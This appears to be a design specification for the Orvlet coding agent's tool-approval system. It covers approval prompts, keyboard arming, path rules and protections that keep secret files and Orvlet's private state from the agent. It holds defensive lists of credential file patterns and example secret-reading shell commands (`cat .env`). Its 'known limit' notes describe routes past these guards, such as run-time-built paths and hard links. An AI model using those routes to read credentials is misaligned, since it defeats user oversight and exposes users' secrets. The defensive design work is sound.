# Tool approvals: prompts, notifications and waiting requests

A tool approval is a question the user must be able to understand, find and answer. The permission
rules themselves (modes, Full access, project rules) are specified in `standalone-desktop.md`; the
per-site browser scope is specified in `browser-use.md`. This document covers how a request is
presented and how the user reaches it.

## Free-text question corrections

A typed AskUserQuestion correction is a user answer, with the same delivery contract as an
option selection. The dialog owns the editable draft; its existing task/request-scoped renderer
store preserves it across task switches. A countdown snooze or snapshot refresh for the same
request must not clear text, change the current question, or submit an empty answer instead.
Submit sends the current draft keyed by the original question text through the existing v4
`resolveInteraction` command. The protocol interaction registry remains the single pending-answer
owner, and the broker normalizes that accepted response into the tool input; the tool response
must expose the correction verbatim (apart from surrounding whitespace) to the model.

Keep CommandInbox admission, session/lease checks, first-response-wins and stale-response rules.
Empty answers still mean an explicitly skipped question or the existing automatic continuation;
never invent a selection to mask missing text. No persisted schema or user-data migration is
required. Verification must distinguish the DOM value, submitted command, tool result and actual
model request; filling a textarea alone does not prove delivery.

## Reverse-RPC request recovery

The existing protocol pending-request owner reannounces unanswered interactions with the same
business request and fresh transport IDs. Settling a request, whether by a reverse-RPC answer,
error, cancellation, timeout or disconnect, first makes that request inactive and removes all
its transport registrations and timers. A response delivered synchronously while an announcement
is being sent must prevent the next timer from being scheduled. Late timer callbacks and duplicate
responses cannot revive it. Recovery does not create another approval owner or change the v4
interaction race, approval options, lease routing or CommandInbox ordering.

Verification: the bootstrap `server-client-request.test.ts` exercises synchronous answers during
the initial send and a retry, errors, cancellation and timeout, and unanswered recovery.

## Plain-English prompts

- The permission service's policy reasons ("High risk tools require explicit approval", "Tool has
  side effects and requires approval", "Critical risk tools require explicit approval") are
  diagnostics. They are never shown in the permission panel, a notification or a list.
- `packages/ui/src/lib/permissionPresentation.ts` is the single mapping from a raw tool id and its
  input to what the user sees:
  - a title that says what Orvlet wants to do ("Allow Orvlet to run a shell command?",
    "Allow Orvlet to control the built-in browser?", "Allow Orvlet to fetch a web page?"). Raw ids
    such as `mcp__node_repl__js` are never the headline; MCP tools read "Use “tool” from server";
  - the exact subject when the input has one: the command, the URL or site (without embedded
    credentials), the file, the search terms or the app. Browser steps show the model's step
    description, every literal site in the code, and the full code on request ("Show the code");
  - why Orvlet asks ("Shell commands can change or delete files, install software and reach the
    internet.") and "Nothing runs until you choose.";
  - Computer Use prompts name the app and the action ("Allow Orvlet to control TextEdit?",
    "Type text in TextEdit", "Press cmd+q in TextEdit") and show the text or keys. A key combo
    that always asks says so. The project option reads "Always allow controlling <app> in this
    project", which is exactly the existing per-app rule; approval semantics are unchanged;
  - a project `ask` rule or a tool that always asks gets its own sentence instead of the raw reason.
    Any other reason text (for example from a hook) is shown as written.
- Workflow confirmations (CreateWorkflow, AmendWorkflow) and SaveWorkflow are the exception to the
  plain-English title: the panel heading (`permission-title`) stays the generic "Permission
  required", and the dedicated block underneath asks the question ("Run this workflow?", "Amend
  this workflow?") above the workflow name, phases and script. Tests and fixtures check the
  question in the workflow block, not in the panel heading.
- The choices keep their order. Full access is not among the numbered choices: it is behind an
  "Other options…" disclosure, unnumbered and without a digit shortcut, and still needs an explicit
  confirmation (Confirm, Enter or a second click). The first click on an unselected Full access
  row only selects it. The focus change during that press cannot count as a separate choice.
  Cancelling a press before the click must leave the previous choice intact. Verify this with
  native pointer events in the built app and check that the command did not run. Digits 1–3
  (plain presses only, never with ⌘, Ctrl or Alt) reach only the numbered choices
  (`partitionPermissionOptions` and `resolvePermissionDigitShortcut` in
  `packages/ui/src/lib/permissionRequest.ts`). Tab from the last choice leaves the list, so the
  disclosure and Confirm are reachable by keyboard.
- Keyboard: ⇧⌘Y / ⇧⌘X (rebindable) answer the open task's visible panel with one-time Approve or
  Deny, never Full access or an "always" rule (`specs/keyboard-navigation.md`). Every keyboard
  answer first passes the focus arming guard below.

## Keyboard arming after focus changes

Orvlet can come forward and put an approval panel under the keyboard without the user deciding to
look at it: an approval notification click, the BLE buddy's unauthenticated "open" button (a
spoofed peripheral can press it), the hardware keypad's focus-required fallback, the Dock, the menu
bar extra, the waiting-approvals indicator, or a new request that mounts while the user types in the
composer. A user who is typing in another app (or in the composer) must not have their next Enter,
Space or digit land on an approval.

- **Disarmed window.** Each approval surface ignores answer keys for
  `APPROVAL_KEYBOARD_ARMING_DELAY_MS` (750 ms, `packages/ui/src/lib/approvalKeyboardArming.ts`)
  after any of: the surface appears (or a new request replaces the one it showed), keyboard focus
  enters it from outside (programmatic focus included), the Orvlet window gains focus, or the page
  becomes visible. The window's activation source is not trusted: every activation, whatever raised
  it, starts the delay.
- **Deliberate pointer.** A pointer press inside the surface arms it at once, and a focus change
  caused by that press does not disarm it. Mouse clicks on the choices, Confirm, Approve, Deny and
  Submit are therefore always immediate; only keys wait.
- **Answer keys.** Enter (any modifiers), Space and plain digits (no ⌘, Ctrl or Alt). In a
  text field only Enter counts, so typing feedback is never swallowed. Arrow keys, Tab and Escape
  are never delayed: they only move the selection or decline/cancel, which is the safe direction.
- **Fresh key-down.** A key counts only when it was pressed after the surface was armed. Every
  auto-repeat key-down of an answer key is ignored, and a key whose press was ignored stays ignored
  (its key-up is also cancelled, so Space cannot activate a button) until it is released, so a key
  held or auto-repeating across the focus change never answers.
- **Shortcuts and keypad.** ⇧⌘Y / ⇧⌘X and the hardware keypad's approve/deny keys (which reach the
  panel as the same window commands, with no key event the panel can see) are consumed without
  answering while the panel is disarmed, in the task's panel and on the Agents page. A held key
  keeps repeating the command: once a command was refused, later ones count as the same held key and
  stay refused, also after the delay, until no command arrived for `APPROVAL_COMMAND_RELEASE_GAP_MS`
  (300 ms, longer than any key-repeat interval), which means the key was released. A keypad approve
  pressed from another app still only brings Orvlet forward (`specs/hardware-keypad-adapter.md`).
- **Visible and announced state.** While disarmed the surface carries `data-approval-keys="paused"`,
  is shown slightly dimmed and shows "Keys are paused for a moment. Click to answer now." in a polite
  live region (`role="status"`, `aria-live="polite"`; the permission panel and question card show it
  in place of their keyboard hint, other surfaces on a reserved line, `ApprovalKeysPausedHint`), so
  screen readers announce it. It returns to normal when the delay ends or the user clicks inside it.
- **Surfaces.** The permission panel (`PermissionDialog`, including the feedback line and the
  editable scope field), plan approval and questions (`ElicitationDialog`), MCP elicitation forms and
  URL requests (`McpElicitationForm`, `McpElicitationUrl`), the generic user-input fallback
  (`V4UserInputDialog`), the Agents page's request panel, the API tool approval dialog
  (`ApiToolHost`, reset per request) and room tool approvals (`RoomDetail`, reset per request), the
  last two through `ApprovalKeyGuard`.
- **Unchanged.** The guard only drops keystrokes in the renderer. Approval ordering, the one-panel
  per pending interaction rule, owner/lease routing, stale-run defences, CommandInbox admission,
  Touch ID verification and the one-time-only rules of shortcuts and notification actions are
  untouched; nothing is answered by the guard itself.
- Verification: `packages/ui/test/approvalKeyboardArming.test.tsx` (the arming model including held
  commands, and the real permission panel, plan approval, MCP form, API tool dialog and room
  approval in jsdom: Enter or a digit within the delay is ignored and works after it, an auto-repeat
  that began before focus is ignored, a refused Space's key-up is cancelled, a click is immediate, a
  window focus disarms again, ⇧⌘Y is consumed while disarmed and a held ⇧⌘Y repeating past the
  delay still does not answer, the paused hint is a polite live region);
  `scripts/verify-approval-focus-guard-electron.mjs` (real Electron, native input events).
- An ApplyPatch or `ast_edit` (with `apply: true`) approval uses the file-write prompt; for a patch
  the subjects are the files named in its headers (at most three are listed).
- Before ApplyPatch executes, its approval shows the complete literal `patch_text` expanded,
  alongside the header-derived file subjects. Added and removed lines, context, create/delete
  headers, moves and every file in a multi-file patch remain visible and unmasked. Scrolling may
  bound the panel height; the patch is not shortened or hidden behind a disclosure. It is rendered
  as inert text, not interpreted HTML or a fabricated whole-file diff. Pending requests do not need
  post-execution `fileChanges`, `changes` or `rawOutput.display` metadata to show this preview.
  Rendering does not answer the request, run the patch, alter raw arguments or broaden options,
  project scope, always-ask rules or CommandInbox admission. Ordinary transcript/history masking
  stays separate from the exact approval payload.
- An edit approval (Edit, MultiEdit, Write) shows the whole-file diff expanded, with the same renderer
  as the side pane (`DiffViewer`: unified, old then new, real line numbers, context lines). The Host
  reads the current file through the workspace's own file service (routed by workspace identity) and
  applies the requested edit literally (`packages/ui/src/lib/permissionEditDiff.ts`). When the file
  cannot be read, is binary or too large, or the edit no longer applies, the fragment preview is shown
  instead, also expanded. The permission owner supplies non-toggleable, forced-open interaction overrides.
  Fragment fallback and every child file in a multi-file edit inherit those overrides; a filename
  and change counts alone cannot replace the old/new consent payload. Ordinary transcript edits
  retain their default collapsed disclosures, and office-mode rendering keeps its existing policy.

## Path rules for file tools

Project rules for tools that name a file or folder (Read, Edit, Write, CreateDocument, MultiEdit, NotebookEdit,
HashlineEdit by its `file_path` (an `Edit` rule covers it, `specs/hashline-edits.md`), Grep, Glob,
security_scan and ResolveConflicts by their `path`, ast_grep; ApplyPatch and ast_edit through their own policies,
`specs/patch-and-structural-edit-tools.md`) match the path three ways
(`core/src/permission/path-rule-matching.ts`):

- as written, normalized relative to the working folder when it lies inside it (so `./a.txt`,
  `sub/../a.txt` and `/repo/sub/../a.txt` all meet a rule for `a.txt`), and as an absolute path
  (so `src/x.ts` meets `/repo/src/*`). Both path subjects and rule patterns normalize backslashes
  to `/` so a Windows separator (`src\x.ts` or `C:\repo\src\x.ts`) cannot bypass a `src/*` deny or
  ask rule. A path outside the working folder is never turned into a relative subject.
- **Case.** On a volume that ignores case (the default on macOS), `A.TXT` and `a.txt` are the same
  file, so **deny** and **ask** rules compare paths without case. **Allow** rules stay exact: a case
  variant never widens what the user allowed, it only asks. Whether the workspace volume ignores
  case is detected once per workspace root (`core/src/permission/path-case-sensitivity.ts`): a case
  variant of the root that has the same file identity (device and inode) means it does; a variant
  that does not exist means it does not. When the root cannot be examined, deny and ask rules ignore
  case (the side that only asks or refuses more). The check runs only for a file tool call when the
  project has a deny or ask rule with a pattern. A path on another volume below the workspace is
  judged by the workspace root's volume.

## Files that may contain secrets

Read has no approval of its own, so without this rule a `.env` file would reach the model (and,
for a cloud provider, leave the computer) without a question. Orvlet asks first.

- **Which files.** A path is resolved against the working folder (so `./.env`, `foo/../.env` and
  `/abs/path/.env` are the same file); when the file exists, its symbolic links are resolved too and
  both the requested path and the target are checked (a link named `notes.txt` that points to
  `.env` asks). A path is a secret file when its name or location is one of
  (`apps/orvlet-cli/packages/core/src/permission/secret-files.ts`):
  - `.env`, `.env.*` and `*.env` — except names ending in `.example`, `.sample` or `.template`
    (`.env.example`, `.env.local.sample`, `prod.env.template` are read without asking);
  - private keys and key stores: `*.pem`, `*.key`, `*.p12`, `*.pfx`, `*.jks`, `*.keystore`,
    `*.kdbx`, and `id_rsa`, `id_dsa`, `id_ecdsa`, `id_ed25519` with any suffix except `.pub`;
  - credential files: `credentials` (any extension), `.credentials*`, `secrets.json|yml|yaml|toml`,
    `.secrets`, `.netrc`, `_netrc`, `.git-credentials`, `.pgpass`, `.htpasswd`, `.npmrc` and
    `.pypirc` (they may hold registry tokens; Orvlet cannot tell without reading them),
    `service-account*.json` and `service_account*.json` (cloud service account keys),
    `.docker/config.json`, `.kube/config`, `.config/gh/hosts.yml`;
  - anything under `.ssh/`, `.gnupg/` or `.aws/`.

  Names are compared without case (`.ENV`, `ID_RSA` count).
- **Hard links.** A hard link is another name for the same file, and nothing in its name or in the
  file says which other names it has (`notes.md` may be `.env` or `~/.aws/credentials`). So a
  regular file with more than one hard link counts as a file that may contain secrets for the same
  calls as below (Read, a Grep or structural search `path`, a path in a patch, a path a shell
  command names), and the "always" choice stores that path. Git never hard-links working-tree
  files, so ordinary checkouts do not ask. Files below a `node_modules` folder are exempt, because
  pnpm, Yarn and Bun hard-link installed packages from their store and asking for each would make
  dependencies unreadable (a hard link to a secret placed inside `node_modules` is therefore not
  caught). The classification is `hardLinkMayExposeSecret` in `@orvlet/shared`
  (`packages/shared/src/secret-file-paths.ts`), next to `isSecretFilePath`; the agent uses it
  through the stat result's `linkCount`, and the knowledge indexer skips such a file with reason "May
  contain secrets" (`specs/knowledge-collections.md`, "What is indexed").
- **Which calls.** Read of such a file; HashlineEdit of such a file (its result shows the edited
  lines, `specs/hashline-edits.md`); Grep, security_scan or ResolveConflicts whose `path` is such a
  file (a folder scan or listing leaves secret files out by name, `specs/security-scan.md`,
  `specs/merge-conflicts.md`); a shell command that names
  such a file anywhere (`cat .env`, `cat .env | head`, `grep KEY .env`, `tail -n 5 ./.env`,
  `less "$HOME/.ssh/id_ed25519"` as far as the path is written literally), except when every
  command that names it only looks at metadata (`ls`, `stat`, `test`, `[`, `du`, `file`,
  `realpath`, `readlink`, `basename`, `dirname`, `touch`). Glob returns names only and never asks.
  A Grep over a folder never returns lines, counts or names of secret files: they are left out and
  the result says "Left out N files that may contain secrets (for example .env). Read one to ask the
  user." Edit and Write keep their own approvals. NotebookEdit asks like Read when its notebook path
  is, or links to, such a file (its result and diff carry the file's text). ApplyPatch asks when any file its
  patch names (added, updated, moved or deleted) may contain secrets, because its result and diff
  carry that file's lines; ast_grep and ast_edit ask when their `path` is such a file, and a folder
  run leaves secret files out (`specs/patch-and-structural-edit-tools.md`).
- **Known limit.** A shell command that reads a whole folder (`grep -r KEY .`) or builds the path
  at run time (`cat $(ls -a | grep env)`) names no secret file and is not caught; it is still
  subject to the normal shell approvals and the command sandbox. The Grep tool is the safe way to
  search a folder. A folder Grep or structural search leaves out secret files by name only: a
  hard-linked file inside the folder is searched without asking.
- **The prompt.** "Allow Orvlet to read a file that may contain secrets?" with the file (or the
  command) and "Passwords, keys and tokens in it would be sent to the model this task uses." The
  choices are **Allow once**, **Always allow reading this file in this project** and **Deny**. Full
  access is never offered from this prompt; "Other options…" is not shown.
  - Allow once releases this call only.
  - The "always" choice stores `{ "toolName": "SecretRead", "ruleContent": "<absolute path>" }`
    (the resolved target) in the project's allow rules; later reads of exactly that file do not ask.
    Nothing else is allowed by it.
- **Order.** The check runs after every other permission decision (modes, rules, hooks, memory
  files). A deny stays a deny. Any other decision (an allow from a mode, a rule, a PreToolUse hook,
  the sandbox's automatic approval, or another ask) becomes this ask unless every secret file of
  the call has a `SecretRead` rule. The ask is `alwaysAsk`, has options policy `secret-read`, and
  the approval reviewer never answers it (hard limit **Credentials, secrets or keychains**).
- **Full access.** Still asks. Full access means "do not ask before changes", not "send my keys".
  Skipping the question for local models was considered and rejected: the file's contents stay in
  the conversation, and later steps may go to another model (a model switch, the compaction or
  title model, a subagent's model, a later resume), so the permission layer cannot know reliably
  that the contents never reach a cloud provider.
- **Plan mode and read-only profiles** ask the same way (Read is otherwise allowed there).
- **Subagents** and **workflow actors** run tools through the same permission flow, so their reads
  ask in the parent task. Workflow actors follow the parent task's permission mode and never get
  Full access merely because the workflow was confirmed (`specs/dynamic-workflows.md`, "Actor
  permissions, tools and untrusted content"). A subagent without a profile permission mode,
  the built-in Explore included, runs in the parent task's mode (`resolveSubagentPermissionMode`
  in `core/src/runtime/methods/subagent.ts`): Explore's Bash asks for a command that is not
  read-only unless the parent is in Full access, and plan mode keeps it read-only.
  **External agents** already ask for every request they send (`specs/external-agents.md`); reads
  they do without asking happen under their own rules.

## Orvlet's private state

Orvlet's data folder (`~/.orvlet`, and a custom storage folder) is readable without asking so the
agent can read its own memory, skills and settings ("Files outside the project"). Some of its files
grant more than any task may hold, so agent tools never read or change them, whatever the mode,
rules, hooks or Full access (`private-state-permission.ts`, `isOrvletPrivateStatePath` in
`packages/shared/src/secret-file-paths.ts`):

- everything below `cli/serve/` (the headless server's owner token, grant signing key, device
  registry, configuration and runtime record, `specs/headless-server.md`);
- every file in `v2/` whose name starts with `credentials.json` or `.credentials.json` (provider
  keys, MCP OAuth tokens, the audit signing key and anchor), `remote-control.json` (paired device
  tokens), `messaging-channels.json` (bot tokens) or `storage-encryption.json`, including their
  temporary, lock and backup files;
- every file whose name starts with `cli/command-sandbox.json` (the command sandbox and private-state
  guard settings; only the Settings page may change them);
- every file whose name starts with `cli/security-findings-seal.key` (the key that seals the security
  findings ledger and each ledger's head record `cli/security-findings-seal.key.head-<hash>.json`,
  `specs/security-finding-validation.md`, "Ledger integrity");
- everything below `chronicle/` (Chronicle's screen memory, text captured from the screen,
  `specs/chronicle-screen-memory.md`);
- the desktop's MCP bridge record (`mcp-bridge/bridge.json`), wherever it is.

The **storage roots** are `~/.orvlet` and a custom storage folder (`ORVLET_STORAGE_DIR`). The
**protected folders** are every folder that holds a private path: the storage roots, their `cli`,
`cli/serve`, `chronicle` and `v2` folders, the MCP bridge folder, and every parent of those (the home
folder and `/` included).

- **File tools.** A Read, Edit, Write, patch, search, Glob, notebook or image call whose path (as
  written, resolved, or after following a symbolic link) is a private path is **denied**. A path is
  resolved through its nearest existing folder, so a file that does not exist yet behind a linked
  folder is caught too (`root -> ~/.orvlet`, then `Write root/lsp.json`).
- **Writes that reach Orvlet's storage only through a link** (`privateStateWriteRefusal`,
  `packages/shared/src/private-state-write-policy.ts`). A write whose path as written is outside
  every storage root but whose resolved path lands inside one is **denied**, whatever file it names,
  except in the writable subfolders (`worktrees/`, `workspace/`, `cli/eval-worktrees/`,
  `eval-worktrees/`, `git-checkpoint-index/`). A path named inside one of those subfolders (a task
  worktree) counts as outside: if it resolves into Orvlet's storage anywhere but its own subfolder,
  it is denied, so a task worktree swapped for a link to the storage root gives no way in. A write
  that names the storage folder directly, outside those subfolders, is treated as before (files
  outside the project ask; the private and write-protected files are denied).
- **The workspace folder is pinned.** Its real path is resolved when the task's tool executor is
  created, before any tool runs, and kept for the life of the agent process. A file tool call made
  after the folder resolves elsewhere (it was swapped for a link) is **denied** with "The workspace
  folder now resolves to a different place than when the task started". If the folder could not be
  resolved when it was pinned, file-tool writes are **denied** (there is no baseline to compare).
- **Only the task's own worktree.** A write that resolves into a task folder inside a writable
  subfolder (`worktrees/<repo>/<task>`, `workspace/<name>`, `cli/eval-worktrees/<run>/<n>`) other
  than the current task's workspace is **denied**, even when it was named there directly.
- **Tool handlers that write files themselves** go through the same guarded path
  (`writeFileGuarded`, `mkdirGuarded`): workflow drafts (`<cwd>/.orvlet/workflow-drafts`), routines
  and their skills (`.orvlet/routines/`, `.orvlet/skills/<name>/SKILL.md`) and project-scope saved
  workflows (`.orvlet/workflows/`). A project `.orvlet` linked into Orvlet's storage therefore cannot
  turn an approved save into a global workflow, skill or routine. The SaveWorkflow confirmation shows
  the destination as it resolves (its folder's real path), not only the path as named. No other tool
  handler or runtime method writes a workspace path with `node:fs` (checked with a search of
  `apps/orvlet-cli/packages/core/src/tool/handlers` and `runtime/methods`).
- **Fail closed.** A path is resolved by walking up only past "not found"; any other error
  (permission denied, a file where a folder should be) or more than 256 missing levels denies the call
  ("Orvlet could not resolve a path this call names").
- **Enforced by the kernel at the write (macOS).** The approval comes before the write, and a check
  in Orvlet's process can always lose a race against a command that keeps swapping a folder for a
  link. So every file mutation of the file system adapter (write, in-place write, exclusive create,
  folder creation including `createParents`, removal) whose path is not a direct path into Orvlet's
  storage outside its writable subfolders runs in a small Node writer process under the same
  Seatbelt guard profile as the agent's shell commands (with the network denied)
  (`packages/shared/src/command-sandbox-spawn/guarded-writer.ts`). Whatever the timing, the kernel
  refuses anything that would land in the storage, a private file or a write-protected setting. The
  writer is started once per profile (about 55 ms), then costs about 5 ms per write instead of about
  1 ms; it talks JSON lines over stdio, validates every message on both sides (the parent with a zod
  schema), never keeps Orvlet running, exits after 30 seconds idle and when Orvlet exits, and fails
  closed ("…sandbox-exec is not available; the file was not written") without Seatbelt. It applies
  whether or not the project turned the shell guard off: the opt-out exists for tools that start their
  own sandbox, which file writes never do. Writes Orvlet makes to its own storage (memory, settings,
  a file tool call the user approved for a named storage path) stay direct, since the guard denies
  the whole storage. Other platforms have no writer; there the checks below are the protection.
- **Checked first, for a clear error.** Before handing the write to the writer (and on every
  platform), the target's folder is resolved again and the same rule applied to any path whose
  folders now lead somewhere other than where they are named
  (`packages/shared/src/command-sandbox-spawn/private-state-write-guard.ts`); on the direct path,
  after the temporary file is written and before it is renamed into place, the folder must still
  resolve to the folder that was checked, or the write is refused and the temporary file removed. The adapter never rewrites a hard-linked file in place
  (its other name may be a protected file): the in-place fallback and the non-atomic write refuse a
  file with more than one link; the normal write replaces the name with a new file, which leaves
  every other link untouched.
- **Write-protected settings.** These start programs or grant trust later, so an Edit, Write, patch
  or notebook call that would change them (as written or through a symbolic link) is **denied** in
  every mode; reading them is allowed. Inside a storage root: `cli/config.json` (hooks and MCP
  servers), `lsp.json` (language servers), `cli/folder-trust.json`, `git-repository-trust-v1.json`
  (repository trust for user Git actions, `specs/git-hardening.md`), `cli/project-mcp-approvals.json`,
  `cli/config-inheritance.json`, `dap.json` (debug adapters, `specs/debugging.md`), the plugin
  records `cli/plugins/installed_plugins.json` and `cli/plugins/known_marketplaces.json` and the
  folders `cli/plugins/marketplaces/` and `cli/plugins/cache/` (`specs/plugin-sources.md`), the
  approval reviewer's adversary-mode policy
  (`cli/approval-reviewer.json` and `cli/reviewer-policy.md`; only the Settings page writes them),
  and the hook and environment trust records under `security/` and `cli/security/`. In the home folder: `~/.agents/mcp.json` (also a project's `.agents/mcp.json`, as
  before), `~/.cursor/mcp.json` and `~/.config/opencode/opencode.json(c)`, the MCP server lists Orvlet
  imports (`specs/config-inheritance.md`). Files match by name prefix, with and without a leading
  dot, so their temporary, lock and backup files are covered. Other files in Orvlet's data folder
  (skills, rules, memory, commands) stay writable by file tools, which ask as usual for files outside
  the project. Shell commands are held to the wider rule of `specs/command-sandbox.md`: the whole
  storage area and the other tools' imported configuration are write-protected under the guard.
- **MCP tools.** Every string argument of an MCP tool call (`mcp__<server>__<tool>`, nested values
  included, a `file://` URL as its path) that names a private path is refused the same way, because
  an MCP server could read the file and return it.
  The exact built-in `mcp__node_repl__js` call's `code` field is JavaScript, rather than one
  filename. Only a cell proven structurally safe by the existing Browser Use site-cell analyzer
  is inspected as code: its actual path-like string and template values, and every other argument
  (including nested arguments), still pass through the same private-path and symbolic-link checks.
  HTTP(S) page URL literals in that proven cell are URLs, not filesystem paths. The trusted browser
  bootstrap may import only the bundled `scripts/browser-client.mjs` from the runtime's plugin root;
  arbitrary imports, altered bootstrap paths, reserved-binding use, computed filesystem access,
  malformed or otherwise unknown programs are refused fail-closed. An approval, hook, Full access,
  tool-name match or longer code cannot release this guard. A modified input is inspected again.
- **Shell and terminal commands** (Bash, `TerminalStart`, `TerminalWrite`). The primary protection
  is structural: on macOS every sandboxed mode denies the private paths, and the private-state
  guard (on by default, with a per-project opt-out the agent cannot change) runs Full access
  commands under a deny-only Seatbelt profile too
  (`specs/command-sandbox.md`, "Orvlet's private state"). A shell can build a path in more ways
  than any text check can follow (parameter expansion, `$'\057…'`, `CDPATH`, `xargs`, split
  terminal writes), so only the OS rule is complete. On top of it, and on Linux, the raw command
  line is checked word by word so the common forms get a clear message before anything runs:
  quotes and backslashes are removed, `~`, `$HOME` and `${HOME}` are expanded, `$NAME` is filled in
  from an assignment on the same line or the environment, and comparisons ignore case. A command is
  **denied** when:
  - a word names a private path, a storage root or its `cli`, `cli/serve` or `v2` folder, or the MCP
    bridge folder;
  - a word still has a glob, brace, variable or substitution and its literal part before that
    could lead into a storage root (`~/.orv*/…`, `~/.orvlet/cli/serv?/…`, `~/*`);
  - `cd`, `pushd` or a `-C`/`--directory` option changes into a storage root or its inner folders
    (`cd`, `cd ~`, `cd ..` and `cd /` are allowed);
  - a command that copies or archives whole folders (`tar`, `rsync`, `cp`, `mv`, `scp`, `zip`,
    `ditto`, `cpio`, `pax`), a recursive `ls -R`, `grep -r`/`-R`, `rm -r`/`-R`, `chmod -R`,
    `chown -R`, an `rg --hidden`/`-uu`/`--no-ignore-dot`, or a `find` that runs or deletes
    (`-exec`, `-execdir`, `-ok`, `-okdir`, `-delete`, `-fprint*`) names a storage root, one of its
    inner folders or one of their parents; such a command without a path works on `.`. Listing
    commands (`find` without those actions, `du`, `tree`, `fd`, `ls`) are not refused.
  - Symbolic links: each word that names a path is resolved (in parallel) through its nearest
    existing folder and checked. At most 1,000 existing paths are resolved per command; a command
    that names more is denied (fail closed). Words whose path does not exist do not count against
    that limit.
- The reason is "Orvlet's own credentials, keys and server tokens are never available to the agent."
  There is no prompt and no rule that allows it; a hook that rewrites the input to such a path is
  denied too. The same paths count as files that may contain secrets, so a folder search or a
  knowledge index leaves them out by name.
- **Hard links.** A symbolic link is followed; a hard link is not recognizable (it is another name
  for the same file). Links to private files cannot be created under the guard, but a hard link that
  already existed is not caught (`specs/command-sandbox.md`, "Limits").
- **Known limit.** Without the Seatbelt layer (a project whose user turned the guard off, or Linux),
  the text check still applies but is a best effort: a shell or program that builds the path in a way the check does not follow
  is not stopped. The guard is the complete protection on macOS.

## Team coordination state

The team tools (`specs/agent-teams.md`) keep their state in Orvlet's own data folder, keyed by the
workspace identity, never in the project, so they are treated like the memory tools:

- `TeamBoard` `list`/`get` and `TeamChannel` `read`/`subscribe` are read tools (permission
  `team.read`): never ask, allowed in Plan mode and in read-only profiles. A channel read also
  moves the reader's own cursor, which is part of reading.
- Every other `TeamBoard`/`TeamChannel` action (permission `team.write`) is low-risk session state:
  it does not ask in Ask before changes, is allowed in Plan mode, and is refused by a read-only
  profile. Hard denies and deny rules still apply first.
- `TeamDispatch` has the Agent tool's permission (`subagent`): it only starts workers; every tool
  call a worker makes is checked and approved on its own, under the task's mode, and shows in the
  task as a subagent approval. A worker's Write in Ask before changes raises an approval in the
  parent task and nothing is written until the user answers
  (`apps/orvlet-cli/packages/bootstrap/test/v4-team-worker-approval.test.ts`). No team action can edit a project file, run a command or approve
  one.

## Plugin changes

`PluginManager` install, enable, disable and remove (`specs/plugin-manager-tool.md`) ask like the
secret-file prompt: after every other decision, in every mode (Full access included), whatever an
allow rule or a `PreToolUse` hook says; a deny stays a deny. The ask has options policy
`plugin-change` (**Allow once** and **Deny**; no "always", no Full access or "Other options…"),
`PermissionRequest` hooks are not run for it, the approval reviewer never answers it, and it counts
as high risk (no **Approve Once** notification button, remote control sends it to the Mac, Touch ID
when that setting is on). The prompt ("Allow Orvlet to install a plugin?") lists the plugin, where
its files come from and every hook and server command; "Show the code" shows the whole plan.
Verification: `apps/orvlet-cli/packages/core/test/plugin-manager-permission.test.ts`,
`packages/ui/test/permissionPluginChange.test.ts`.

## Sandbox escalation

`RequestPermissions` (`specs/request-permissions-tool.md`) and the on-failure retry of a blocked
command (`specs/command-sandbox.md`, "Asking to run outside the sandbox") ask with options policy
`sandbox-escalation`: **Allow once** and **Deny** only, after every other decision, in every mode
(Full access included), never answered by a rule, a hook or the approval reviewer, and never stored.
The prompts read "Give sandboxed commands more access for this turn?" (with each folder and host)
and "Run this command again without the sandbox?" (with the command and the blocked line).

## Account steps in a web page

A browser step that types into a password, verification-code or card field, submits a form that
has one, or runs a page script on such a page is held where it is about to act, after the browser
cell itself was allowed (`specs/browser-account-actions-v153-row-1374.md`). The task asks again, as
tool `BrowserAccountAction` with options policy `account-action`: **Allow once** and **Deny** only,
in every mode (Full access included), never answered by a rule, a site grant, a hook or the approval
reviewer (hard limit `credentials`), never stored, and high risk (remote control and chat channels
send it to the Mac). The prompt reads "Let Orvlet do this account step in the browser?" with the
site, the field and the step; nothing typed is shown, because nothing typed is sent.

## Files outside the project

A task works in its project folder. When a file tool names a path outside it, the approval says so
and names the folder, like OpenCode's `external_directory` permission. Before this rule Read, Grep
and Glob read anywhere without asking, "Accept edits" let Edit and Write change files anywhere, and
ApplyPatch refused outside paths outright; the rule below replaces all three behaviors.

- **Which calls.** Read, Edit, Write, CreateDocument, MultiEdit, HashlineEdit, NotebookEdit, Grep and Glob (their
  path field), ast_grep, ast_edit, security_scan, ResolveConflicts and GenerateImage (`path`), and ApplyPatch (every path its patch names, including `Move to`).
  A path is resolved against the working folder; when it or its nearest existing parent exists,
  symbolic links are resolved too, so a link inside the project that points out of it counts as
  outside. Shell commands are not inspected: the command sandbox limits where they write, and
  the folders allowed here are added to its writable folders (below).
- **Inside.** The workspace root and everything below it (by resolved path) never asks, and so do
  a multi-folder project's additional folders (`specs/multi-folder-projects.md`). Also exempt:
  the per-user temporary folder (`os.tmpdir()`) for reads and writes, and Orvlet's own data folder
  (`~/.orvlet`, and `ORVLET_STORAGE_DIR` when set, where skills, plugins, memory and saved command
  output live) for reads. The memory folder keeps its own rule: Write/Edit of a Markdown file
  inside it and the memory tools (`MemoryRetain`, `MemoryEdit`, `MemoryRecall`, `MemoryReflect`,
  `specs/agent-memory.md`) never ask and are allowed in Plan mode; a read-only agent profile
  refuses the two that write (permission `memory.write`). The exception is pinning: a pinned
  memory is sent with every request, so `MemoryEdit pin`, `MemoryEdit set_layer` to `pinned` and
  `MemoryRetain` with `layer: pinned` resolve to permission `memory.pin` (rule key `memory.pin`),
  which always asks, in every mode including Full access, and offers no "always allow" for the
  task (`askOptions.allowAlways: false`). Hard denies still apply first. An approved call records
  `pinnedBy: user` in the memory; without that record the memory is not loaded as pinned.
  `MemoryEdit delete` (permanent deletion with every derived copy,
  `specs/memory-review-corrections.md`) resolves to permission `memory.delete` (rule key
  `memory.delete`, high risk) and asks the same way: always, in every mode, without "always allow";
  a read-only profile refuses it.
- **The folder.** For a file, its parent folder; for a folder argument (Grep, Glob, ast_grep
  `path`), the folder itself. A patch with several outside paths names each folder (at most three
  are listed, then "and N more").
- **Order.** The check runs after the other permission decisions and before the secret-file check:
  a deny stays a deny; in **Full access** nothing asks (Full access already means "do not ask before
  changes", and Edit and Write already wrote anywhere in it); otherwise an allow (a mode, a rule, a
  hook, "Accept edits", plan mode's read allowance) or an ask becomes the outside-the-project ask
  unless every folder is allowed (below). The ask is `alwaysAsk` (no hook turns it into a silent
  allow) and the approval reviewer never answers it. When a call also reads a file that may contain
  secrets, the secret-file prompt is shown instead (it is stricter and never offers "always" for a
